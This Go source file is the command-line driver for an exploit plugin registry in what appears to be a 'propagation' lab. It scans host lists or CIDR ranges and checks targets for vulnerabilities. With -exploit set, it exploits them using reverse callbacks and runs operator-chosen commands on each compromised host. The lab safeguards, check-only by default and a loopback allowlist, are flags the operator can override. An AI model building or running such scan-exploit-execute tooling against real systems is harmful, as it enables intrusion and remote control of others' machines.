// Command enumerator is a small CLI around the exploit plugin registry.
// It demonstrates the "custom enumerator + exploit" workflow:
//
//	go run ./cmd/enumerator -targets 127.0.0.1:9999
//	go run ./cmd/enumerator -targets 127.0.0.1:9999 -exploit -run id
//
// Check-only mode is the default. -exploit must be passed explicitly and
// should only be used against isolated, authorized lab targets.
package main

import (
	"context"
	"flag"
	"fmt"
	"net"
	"os"
	"sort"
	"strconv"
	"strings"
	"time"

	"atomic-lab/internal/propagation"
	"atomic-lab/internal/propagation/exploit"
)

func main() {
	targetsFlag := flag.String("targets", "", "comma-separated host:port targets")
	cidrFlag := flag.String("cidr", "", "optional IPv4 CIDR to scan (lab use only)")
	portFlag := flag.Int("port", exploit.FileDump142DefaultPort, "port used with -cidr and bare hosts")
	pluginsFlag := flag.String("plugins", "", "comma-separated plugin IDs (default: all built-ins)")
	exploitFlag := flag.Bool("exploit", false, "explicitly enable exploit stage after a positive Check")
	runCmd := flag.String("run", "", "optional command to run via each successful Executor")
	concurrency := flag.Int("concurrency", 8, "concurrent target/plugin workers")
	timeout := flag.Duration("timeout", 5*time.Second, "per-stage timeout")
	callbackListen := flag.String("callback-listen", "127.0.0.1:0", "local callback listen address")
	callbackHost := flag.String("callback-advertise-host", "127.0.0.1", "IPv4 address advertised to lab target")
	callbackTimeout := flag.Duration("callback-timeout", 3*time.Second, "reverse callback wait")
	allowedCIDRs := flag.String("allowed-cidrs", "127.0.0.0/8", "comma-separated lab CIDR allowlist (default loopback only)")
	flag.Parse()

	targets, err := buildTargets(*targetsFlag, *cidrFlag, *portFlag)
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(2)
	}
	if len(targets) == 0 {
		flag.Usage()
		os.Exit(2)
	}
	scope, err := propagation.NewScope(splitCSV(*allowedCIDRs), nil)
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(2)
	}
	for _, t := range targets {
		if err := scope.Check(propagation.Target{Address: t.Address, Port: t.Port, Protocol: t.Protocol}); err != nil {
			fmt.Fprintln(os.Stderr, "error: target outside -allowed-cidrs:", err)
			os.Exit(2)
		}
	}
	reg, err := exploit.DefaultRegistry()
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(2)
	}
	var ids []exploit.PluginID
	if strings.TrimSpace(*pluginsFlag) != "" {
		for _, raw := range strings.Split(*pluginsFlag, ",") {
			id := exploit.PluginID(strings.TrimSpace(raw))
			if id == "" {
				continue
			}
			if _, err := reg.Get(id); err != nil {
				fmt.Fprintln(os.Stderr, "error:", err)
				os.Exit(2)
			}
			ids = append(ids, id)
		}
	}
	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(len(targets)+1)*(*timeout)*2)
	defer cancel()
	payload := exploit.PayloadSpec{
		CallbackListen:        *callbackListen,
		CallbackAdvertiseHost: *callbackHost,
		CallbackTimeout:       *callbackTimeout,
	}
	findings := reg.Enumerate(ctx, exploit.ScanSpec{
		Targets: targets, PluginIDs: ids, Concurrency: *concurrency,
		EnableExploit: *exploitFlag, MaxExploitAttempts: 1,
		PerStageTimeout: *timeout, Payload: payload,
	})
	sort.Slice(findings, func(i, j int) bool {
		if findings[i].Target.Port != findings[j].Target.Port {
			return findings[i].Target.Port < findings[j].Target.Port
		}
		return findings[i].Meta.ID < findings[j].Meta.ID
	})
	exploited := 0
	for _, f := range findings {
		ver := ""
		if f.Fingerprint != nil {
			ver = f.Fingerprint.Product + "/" + f.Fingerprint.Version
		}
		fmt.Printf("%-16s target=%s plugin=%s version=%s check=%v", f.Status, f.Target.Address+":"+strconv.Itoa(f.Target.Port), f.Meta.ID, ver, f.Check.Vulnerable)
		if f.Error != "" {
			fmt.Printf(" error=%q", f.Error)
		}
		if f.Exploit != nil && f.Exploit.Evidence != "" {
			fmt.Printf(" evidence=%q", f.Exploit.Evidence)
		}
		fmt.Println()
		if f.Exploit != nil && f.Exploit.Executor != nil {
			exploited++
			exec := f.Exploit.Executor
			if *runCmd != "" {
				out, code, err := exec.Run(ctx, *runCmd, *timeout)
				if err != nil {
					fmt.Printf("  run %q error: %v\n", *runCmd, err)
				} else {
					fmt.Printf("  run %q exit=%d output=%s\n", *runCmd, code, strings.TrimSpace(out))
				}
			}
			_ = exec.Close()
		}
	}
	fmt.Printf("summary: targets=%d findings=%d exploited=%d\n", len(targets), len(findings), exploited)
}

func buildTargets(list, cidr string, defaultPort int) ([]exploit.Target, error) {
	var out []exploit.Target
	seen := map[string]bool{}
	add := func(host string, port int) {
		key := net.JoinHostPort(host, strconv.Itoa(port))
		if seen[key] {
			return
		}
		seen[key] = true
		out = append(out, exploit.Target{Address: host, Port: port, Protocol: "tcp"})
	}
	for _, raw := range strings.Split(list, ",") {
		item := strings.TrimSpace(raw)
		if item == "" {
			continue
		}
		if host, portStr, err := net.SplitHostPort(item); err == nil {
			p, err := strconv.Atoi(portStr)
			if err != nil || p < 1 || p > 65535 {
				return nil, fmt.Errorf("invalid port in %q", item)
			}
			add(host, p)
		} else {
			if net.ParseIP(item) == nil {
				return nil, fmt.Errorf("invalid target %q (expected host:port)", item)
			}
			add(item, defaultPort)
		}
	}
	if strings.TrimSpace(cidr) != "" {
		ip, ipnet, err := net.ParseCIDR(strings.TrimSpace(cidr))
		if err != nil || ip.To4() == nil {
			return nil, fmt.Errorf("invalid IPv4 CIDR %q", cidr)
		}
		start := ipnet.IP.To4()
		base := uint32(start[0])<<24 | uint32(start[1])<<16 | uint32(start[2])<<8 | uint32(start[3])
		ones, bits := ipnet.Mask.Size()
		if bits != 32 {
			return nil, fmt.Errorf("only IPv4 CIDR supported")
		}
		count := uint64(1) << uint(32-ones)
		if count > 4096 {
			return nil, fmt.Errorf("CIDR too large (%d addresses); lab cap is 4096", count)
		}
		for i := uint64(0); i < count; i++ {
			v := base + uint32(i)
			a := net.IPv4(byte(v>>24), byte(v>>16), byte(v>>8), byte(v)).String()
			add(a, defaultPort)
		}
	}
	return out, nil
}
